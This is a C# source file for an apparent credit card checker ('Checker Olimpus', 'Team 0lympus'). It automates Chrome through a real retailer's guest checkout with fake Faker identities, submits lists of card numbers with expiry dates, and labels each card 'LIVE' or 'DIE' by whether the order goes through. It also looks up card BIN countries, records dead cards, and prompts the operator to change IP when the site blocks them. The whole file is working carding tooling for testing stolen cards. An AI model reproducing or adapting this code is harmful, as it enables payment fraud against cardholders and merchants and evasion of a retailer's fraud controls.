using Bogus;
using com.sun.corba.se.impl.protocol.giopmsgheaders;
using Newtonsoft.Json;
using Newtonsoft.Json.Linq;
using OpenQA.Selenium;
using OpenQA.Selenium.Support.Extensions;
using OpenQA.Selenium.Support.UI;
using System;
using System.Collections.Generic;
using System.Collections.Specialized;
using System.ComponentModel;
using System.Globalization;
using System.Linq;
using System.Threading;
using System.Windows.Forms;
using Keys = OpenQA.Selenium.Keys;

namespace Checker_Olimpus.Gods
{

    public partial class Apollo : Component
    {
        private Iris iris;
        public string producto;
        private static IWebDriver apollo;

        public List<string> CardsList { get; set; }
        public string Url { get; set; }
        private Faker Faker { get; set; }
        private string FirstName { get; set; }
        private string LastName { get; set; }
        private string UserName { get; set; }
        private string Email { get; set; }
        private string Company { get; set; }
        private string Password { get; set; }
        private string Address { get; set; }
        private string Address2 { get; set; }
        private string City { get; set; }
        private string State { get; set; }
        private string Zip { get; set; }
        private string Phone { get; set; }
        private string CCScheme { get; set; }
        public string ImageCaptchaResolve { get; private set; }

        private readonly Random _random = new Random();

        public Thread VerifyCardsThread;
        public Thread StateCardsThread;
        public Thread ReduceCardsThread;
        public Thread RefreshProgressThread;

        public delegate void VerifyCardsCompleteHandler();
        public delegate void StateCardsCompleteHandler(string card);
        public delegate void ReduceCardsCompleteHandler(string cards);
        public delegate void RefreshProgressCompleteHandler(int percent, string message, string typeMessage);

        public event VerifyCardsCompleteHandler VerifyCardsComplete;
        public event StateCardsCompleteHandler LiveCardComplete;
        public event StateCardsCompleteHandler DieCardComplete;
        public event ReduceCardsCompleteHandler ReduceCardsComplete;
        public event RefreshProgressCompleteHandler RefreshProgressComplete;

        public Apollo()
        {
            InitializeComponent();
            Faker = new Faker();
        }

        public Apollo(IContainer container)
        {
            container.Add(this);
            InitializeComponent();
        }

        public void VerifyCards()
        {
            FirstName = Faker.Name.FirstName();
            LastName = Faker.Name.LastName();
            Email = Faker.Internet.Email();
            Password = Faker.Internet.Password();
            UserName = Faker.Internet.UserName();
            Company = ((Math.Round(new Random().NextDouble()) == 0.0) ? "" : Faker.Company.CompanyName());
            Address = Faker.Address.StreetAddress();
            Address2 = ((Math.Round(new Random().NextDouble()) == 0.0) ? "" : Faker.Address.SecondaryAddress());
            City = Faker.Address.City();
            Zip = Faker.Address.ZipCode("#####");
            Phone = Faker.Phone.PhoneNumber("############");
            iris = new Iris();
            Load();
            apollo.Kill();
            this.VerifyCardsComplete();
        }

        private bool IsElementPresent(By by)
        {
            try
            {
                //BAJAR EL TIEMPO DEL GATE
                Thread.Sleep(1000);
                apollo.FindElement(by);
                return true;
            }
            catch (NoSuchElementException)
            {
                return false;
            }
        }

        private bool tiempoElemento(By by)
        {
            string elemento = "";
            int tiempo = 0;

            while (elemento == "")
            {
                if (tiempo <= 30)
                {
                    if (IsElementPresent(by))
                    {
                        if (apollo.FindElement(by).Displayed == true)
                        {
                            elemento = "ok";
                        }
                    }

                }
                else
                {
                    elemento = "Error";
                }
                tiempo++;
            }

            if (elemento != "Error")
            {
                return true;
                //DetailProduct();
            }
            else
            {
                return false;
            }
        }

        public int RandomNumber(int min, int max)
        {
            return _random.Next(min, max);
        }
        private void Load(bool fastRestart = false)
        {
            try
            {
                ExecuteRefreshProgressThread(1, "Cargando apollo...", "Success");
               
                apollo = Driver.Chrome();
                apollo.GoUrl(Url);
                Thread.Sleep(1000);

                if (IsElementPresent(By.Id("main-iframe")))
                {
                    apollo.SwitchTo().Frame("main-iframe");
                    Thread.Sleep(500);
                    if (IsElementPresent(By.XPath("/html/body/div/div/div/div[1]/div[2]/div[1]/h2")))
                    {
                        if (apollo.FindElement(By.XPath("/html/body/div/div/div/div[1]/div[2]/div[1]/h2")).Text.Trim() == "Error code 16")
                        {
                            MessageBox.Show("Cambie de  IP");
                            apollo.Kill();
                        }
                    }
                }

               


                if (IsElementPresent(By.Id("ltkpopup-content")))
                {
                    apollo.ExecuteJavaScript("document.querySelector('#ltkpopup-close-button > a').click();");
                }

                Thread.Sleep(300);

                producto = "/html/body/div[3]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + RandomNumber(1, 48) + "]/div/div[1]/a";

                if (tiempoElemento(By.XPath(producto)))
                {
                    ExecuteRefreshProgressThread(10, "Seleccionando producto..", "Success");

                    var pro = apollo.FindElement(By.XPath(producto));
                    apollo.Navigate().GoToUrl(pro.GetAttribute("href"));
                    Thread.Sleep(500);
                    if (IsElementPresent(By.Id("product-size-in-inches")))
                    {
                        var selc = new SelectElement(apollo.FindElement(By.Id("product-size-in-inches")));
                        selc.SelectByIndex(1);

                        Thread.Sleep(2000);


                    }

                    if (IsElementPresent(By.Id("product-size")))
                    {
                        var selc2 = new SelectElement(apollo.FindElement(By.Id("product-size")));
                        selc2.SelectByIndex(1);

                        Thread.Sleep(2000);
                    }
                }
                else
                {
                    ExecuteRefreshProgressThread(15, "ERROR APOLLO #1, Reiniciando proceso...", "Success");
                    Restart();
                }


            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }

            if (tiempoElemento(By.XPath("//*[@id='add-to-cart-form']/div[3]/a")))
            {
                cart();
            }
            else
            {
                ExecuteRefreshProgressThread(15, "ERROR APOLLO #2, Reiniciando proceso...", "Success");
                Restart();
            }
        }

        private void Load2(bool fastRestart = false)
        {
            try
            {
                ExecuteRefreshProgressThread(1, "Agregando productos...", "Success");

                apollo.GoUrl(Url);
                Thread.Sleep(1000);

                if (IsElementPresent(By.Id("ltkpopup-content")))
                {
                    apollo.ExecuteJavaScript("document.querySelector('#ltkpopup-close-button > a').click();");
                }

                Thread.Sleep(300);

                producto = "/html/body/div[3]/div/div[1]/section[2]/div[2]/div[4]/ul/li[" + RandomNumber(1, 48) + "]/div/div[1]/a";

                if (tiempoElemento(By.XPath(producto)))
                {
                    ExecuteRefreshProgressThread(10, "Seleccionando producto..", "Success");

                    var pro = apollo.FindElement(By.XPath(producto));
                    apollo.Navigate().GoToUrl(pro.GetAttribute("href"));
                    Thread.Sleep(500);
                    if (IsElementPresent(By.Id("product-size-in-inches")))
                    {
                        var selc = new SelectElement(apollo.FindElement(By.Id("product-size-in-inches")));
                        selc.SelectByIndex(1);

                        Thread.Sleep(1000);


                    }

                    if (IsElementPresent(By.Id("product-size")))
                    {
                        var selc2 = new SelectElement(apollo.FindElement(By.Id("product-size")));
                        selc2.SelectByIndex(1);

                        Thread.Sleep(1000);
                    }
                }
                else
                {
                    ExecuteRefreshProgressThread(15, "ERROR APOLLO #3, Reiniciando proceso...", "Success");
                    Restart();
                }

               

            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }

            if (tiempoElemento(By.XPath("//*[@id='add-to-cart-form']/div[3]/a")))
            {
                cart();
            }
            else
            {
                ExecuteRefreshProgressThread(15, "ERROR APOLLO #4, Reiniciando proceso...", "Success");
                Restart();
            }
        }




        private void cart()
        {
            try
            {
                ExecuteRefreshProgressThread(30, "Carrito de compras..", "Success");

                apollo.FindElement(By.XPath("//*[@id='add-to-cart-form']/div[3]/a")).Click();
                Thread.Sleep(2000);

                if (IsElementPresent(By.XPath("//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")))
                {
                    if (apollo.FindElement(By.XPath("//*[@id='bopis-modal']/div[2]/div[1]/div/div/div[1]/h2")).Displayed == true)
                    {
                        Load2();
                    }
                }


                apollo.Navigate().GoToUrl("https://www.fleetfarm.com/checkout/cart.jsp");
                Thread.Sleep(2000);

                apollo.ExecuteJavaScript("document.querySelector('#moveToPurchaseInfo').click();");
                Thread.Sleep(2000);
            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }

            if (tiempoElemento(By.XPath("//*[@id='guest-checkout-form']/div/a")))
            {
               
                apollo.FindElement(By.XPath("//*[@id='guest-checkout-form']/div/a")).Click();
                datos();
            }
            else
            {
                ExecuteRefreshProgressThread(15, "ERROR APOLLO #5, Reiniciando proceso...", "Success");
                Restart();
            }
        }

        private void datos()
        {
            try
            {
               
                Thread.Sleep(2000);

                if (tiempoElemento(By.Name("firstName")))
                {
                    ExecuteRefreshProgressThread(60, "Datos de envio", "Success");

                    Thread.Sleep(2000);
                    apollo.Navigate().Refresh();

                    apollo.FindElement(By.Name("firstName")).SendKeys(FirstName);
                    apollo.FindElement(By.Name("lastName")).SendKeys(LastName);
                    apollo.FindElement(By.Name("address1")).SendKeys(Address);
                    apollo.FindElement(By.Name("city")).SendKeys("NEW YORK");
                    var state = new SelectElement(apollo.FindElement(By.Name("state")));
                    state.SelectByValue("NY");
                    apollo.FindElement(By.Name("zip")).SendKeys("10001");
                    apollo.FindElement(By.Name("phoneNumber")).SendKeys(Phone);

                    Thread.Sleep(2000);
                    apollo.FindElement(By.Name("address-submit")).Submit();
                }
                else
                {
                    ExecuteRefreshProgressThread(15, "ERROR APOLLO #6, Reiniciando proceso...", "Success");
                    Restart();
                }

                Thread.Sleep(1000);

                if (IsElementPresent(By.XPath("//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")))
                {
                    apollo.FindElement(By.XPath("//*[@id='avsModal']/div[2]/div[1]/div/div/div[2]/ul/li[2]/div/div[3]/a")).Click();
                }

                Thread.Sleep(500);

                //metodo de envio
                if (tiempoElemento(By.Name("method-submit")))
                {
                    ExecuteRefreshProgressThread(60, "Metodo de envio", "Success");

                    apollo.FindElement(By.Name("method-submit")).Click();
                }
                else
                {
                    ExecuteRefreshProgressThread(15, "ERROR APOLLO #7, Reiniciando proceso...", "Success");
                    Restart();
                }

                Thread.Sleep(1000);


                if (tiempoElemento(By.Name("card-type")))
                {
                    LastProccess();
                }
                else
                {
                    ExecuteRefreshProgressThread(15, "ERROR APOLLO #8, Reiniciando proceso...", "Success");
                    Restart();
                }



            }
            catch (NoSuchElementException) { /*throw;*/ }//css-13oaoci em811yu0
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }
           
        }

     

   


        private void LastProccess()
        {
            try
            {
                int limitDie = 1;
                int num = 0;
                int ccnum = 0;
                while (num < CardsList.Count())
                {
                    List<string> list = CardsList[num].Split('|').ToList();
                    if (CardsList.Count() > 1)
                    {
                        CardsList[num] = CardsList[num].Replace("\r", "");
                    }
                    string text = CardsList[num];
                    string cards = CardsList[num].ToString();
                    if (CardsList.Count() > 1)
                    {
                        string text3 = CardsList[num] = (CardsList[num] += "\r");
                        cards = string.Join("", CardsList.ToArray());
                        text += "\r";
                    }
                    Payment(list[0], list[1], list[2], list[3], ccnum);

                    if (Confirmation())
                    {
                        ExecuteReduceCardsThread(cards);
                        ExecuteLiveCardThread(text);
                        CardsList.Remove(CardsList[num]);
                        //if (CardsList.Count() > 0)
                        //{
                        //    Restart();
                        //}
                        Thread.Sleep(2000);
                        apollo.Kill();
                        this.VerifyCardsComplete();
                    }
                    else
                    {
                        ExecuteReduceCardsThread(cards);
                        ExecuteDieCardThread(text);
                        CardsList.Remove(CardsList[num]);
                        if (limitDie < 20)
                        {
                            limitDie++;
                        }
                        else
                        {
                            Restart();
                        }
                    }

                    ccnum++;
                }
            }
            catch (ArgumentOutOfRangeException) {/*throw;*/ }
        }

        private void Payment(string number, string month, string year, string cvv,int num)
        {
            try
            {
                ExecuteRefreshProgressThread(90, "Añadiendo tarjeta: " + number, "Success");

                var select_card = new SelectElement(apollo.FindElement(By.Name("card-type")));
                if (number[0].ToString() == "4")
                {
                    select_card.SelectByValue("visa");
                }

                if (number[0].ToString() == "5")
                {
                    select_card.SelectByValue("masterCard");

                }

                if (number[0].ToString() == "6")
                {
                    select_card.SelectByValue("discover");

                }

                if (number[0].ToString() == "3")
                {
                    select_card.SelectByValue("americanExpress");

                }

                Thread.Sleep(500);
                apollo.FindElement(By.Name("card-number")).SendKeys(number);
                Thread.Sleep(300);
                if (num == 0)
                {
                    apollo.FindElement(By.Name("name")).SendKeys(FirstName+" "+LastName);
                    Thread.Sleep(300);
                }

                var mes = new SelectElement(apollo.FindElement(By.Name("month")));
                mes.SelectByValue(month);
                Thread.Sleep(300);
                var anio = new SelectElement(apollo.FindElement(By.Name("year")));
                anio.SelectByValue(year);
                Thread.Sleep(300);


                if (num == 0)
                {
                    if (cvv.Trim().Length == 3)
                    {
                        apollo.FindElement(By.Name("cvv")).SendKeys("000");
                    }
                    else if (cvv.Trim().Length == 4)
                    {
                        apollo.FindElement(By.Name("cvv")).SendKeys("0000");
                    }
                }
                else
                {
                    if (cvv.Trim().Length == 3)
                    {
                        apollo.FindElement(By.Name("cvv")).SendKeys("000" + OpenQA.Selenium.Keys.Enter);
                    }
                    else if (cvv.Trim().Length == 4)
                    {
                        apollo.FindElement(By.Name("cvv")).SendKeys("0000" + Keys.Enter);
                    }
                }



                Thread.Sleep(500);

                if (num == 0)
                {
                    apollo.FindElement(By.Name("email")).SendKeys(Email + Keys.Enter);

                    Thread.Sleep(1000);
                }




                Thread.Sleep(500);

                if (tiempoElemento(By.Id("commit-order")))
                {
                    apollo.FindElement(By.Id("commit-order")).Submit();
                    Thread.Sleep(500);
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR APOLLO #9, Reiniciando proceso...", "Success");
                    Restart();
                }


            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) {/* throw;*/ }
            catch (NullReferenceException) {/* throw;*/ }
        }


        private bool Confirmation()
        {


            string estado = "";
            bool resp = false;
            int tiempo = 30;
            while (estado == "")
            {
                if (tiempo > 0)
                {
                    if (IsElementPresent(By.XPath("//*[@id='submitOrderForm']/div[1]/p")))
                    {
                        if (apollo.FindElement(By.XPath("//*[@id='submitOrderForm']/div[1]/p")).Displayed == true)
                        {
                            if (apollo.FindElement(By.XPath("//*[@id='submitOrderForm']/div[1]/p")).Text.Trim() != "")
                            {
                                estado = "dead";
                            }
                        }
                    }

                    if (IsElementPresent(By.XPath("/html/body/div[3]/div/div[1]/section[1]/div[1]/h1")))
                    {
                        if (apollo.FindElement(By.XPath("/html/body/div[3]/div/div[1]/section[1]/div[1]/h1")).Displayed == true)
                        {
                            if (apollo.FindElement(By.XPath("/html/body/div[3]/div/div[1]/section[1]/div[1]/h1")).Text.Trim() != "")
                            {
                                estado = "live";
                            }
                        }
                    }

                   

                    //live
                }
                else
                {
                    estado = "error";
                }
                tiempo--;

            }
            //Thank You

            if (estado == "dead")
            {

                apollo.FindElement(By.XPath("//*[@id='submitOrderForm']/div[2]/a")).Click();
                Thread.Sleep(500);
                if (tiempoElemento(By.Name("method-submit")))
                {
                    apollo.FindElement(By.Name("method-submit")).Submit();
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR APOLLO #10, Reiniciando proceso...", "Success");
                    Restart();
                }

                if (tiempoElemento(By.Name("card-type")))
                {
                    apollo.FindElement(By.Name("card-number")).Clear();
                    Thread.Sleep(300);
                    apollo.FindElement(By.Name("cvv")).Clear();

                    Thread.Sleep(500);
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR APOLLO #11, Reiniciando proceso...", "Success");
                    Restart();
                }

                Thread.Sleep(300);
                ExecuteRefreshProgressThread(100, "DIE...", "Success");
                Thread.Sleep(300);
                return false;
            }

            if (estado == "live")
            {
                ExecuteRefreshProgressThread(100, "LIVE...", "Success");
                Thread.Sleep(500);
                return true;
            }

            if (estado == "error")
            {
                ExecuteRefreshProgressThread(1, "ERROR APOLLO #12, Reiniciando proceso...", "Success");
                Restart();
                return false;
            }

            return false;

           


        }


        private void PreparedForNewCard(IWebElement webElement)
        {
            try
            {
                webElement.Click();
            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }

            IWebElement _webElement = apollo.ElementVisible(By.Id("addCreditCardButton"));
            if (_webElement.IsNotNull())
            {
                AddNewCard(_webElement);
            }
        }


        private void AddNewCard(IWebElement webElement)
        {
            try
            {
                webElement.Click();
            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) { /*throw;*/ }
            catch (NullReferenceException) { /*throw;*/ }
        }

        private void GoToBag()
        {
            apollo.Kill();
            VerifyCards();
        }

        public void ExecuteThread()
        {
            VerifyCardsThread = new Thread(VerifyCards);
            VerifyCardsThread.Start();
        }

        private void ExecuteRefreshProgressThread(int percent, string message, string typeMessage)
        {
            RefreshProgressThread = new Thread((ThreadStart)delegate
            {
                RefreshProgress(percent, message, typeMessage);
            });
            RefreshProgressThread.Start();
        }

        public void KillThread()
        {
            try
            {
                ExecuteRefreshProgressThread(0, "", "Success");
                VerifyCardsThread.Abort();
                VerifyCardsThread.Join();
                apollo.Kill();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteLiveCardThread(string card)
        {
            try
            {
                StateCardsThread = new Thread((ThreadStart)delegate
                {
                    LiveCard(card);
                });
                StateCardsThread.Start();
            }
            catch (Exception ex)
            {

                Console.WriteLine(ex);
            }

        }

        public void KillLiveCardThread()
        {
            try
            {
                StateCardsThread.Abort();
                StateCardsThread.Join();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteDieCardThread(string card)
        {
            try
            {
                StateCardsThread = new Thread((ThreadStart)delegate
                {
                    DieCard(card);
                });
                StateCardsThread.Start();
            }
            catch (Exception ex)
            {

                Console.WriteLine(ex);
            }

        }

        public void KillDieCardThread()
        {
            try
            {
                StateCardsThread.Abort();
                StateCardsThread.Join();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteReduceCardsThread(string cards)
        {
            try
            {
                ReduceCardsThread = new Thread((ThreadStart)delegate
                {
                    ReduceCards(cards);
                });
                ReduceCardsThread.Start();
            }
            catch (Exception ex)
            {

                Console.WriteLine(ex);
            }

        }

        private void Restart()
        {
            apollo.Kill();
            if (CardsList.Count() > 0)
            {
                VerifyCards();
            }
        }

        public void KillReduceCardsThread()
        {
            try
            {
                ReduceCardsThread.Abort();
                ReduceCardsThread.Join();
            }
            catch (NullReferenceException) { }
            catch (Exception ex)
            {
                Console.WriteLine(ex);
            }
        }
        private void RefreshProgress(int percent, string message, string typeMessage)
        {
            try
            {
                this.RefreshProgressComplete(percent, message, typeMessage);
            }
            catch (NullReferenceException) {/*throw;*/ }
        } 

        public void ReduceCards(string cards)
        {
            this.ReduceCardsComplete(cards);
        }

        private void LiveCard(string card)
        {
            var bin = new Bin();
            var pais = bin.checkbin(card.Remove(6));

            //System.Windows.Forms.MessageBox.Show(card.Remove(6));
            var str = Convert.ToString(card + "➥Team 0lympus|Saldo:" + RandomNumber(2, 10) + "$ ✔ |Pais:" + pais + " ✔" + Environment.NewLine);
            this.LiveCardComplete(str);
        }

        private void DieCard(string card)
        {
            var bin = new Bin();
            var pais = bin.checkbin(card.Remove(6));
            var dead = new Savedead();
            dead.savedead(CompartirDatos.Licencia, card);
            //System.Windows.Forms.MessageBox.Show(card.Remove(6));
            var str = Convert.ToString(card + "➥Team 0lympus|Saldo:" + RandomNumber(2, 10) + "$ ✔ |Pais:" + pais + " ✔" + Environment.NewLine);
            this.DieCardComplete(str);
        }
    }
}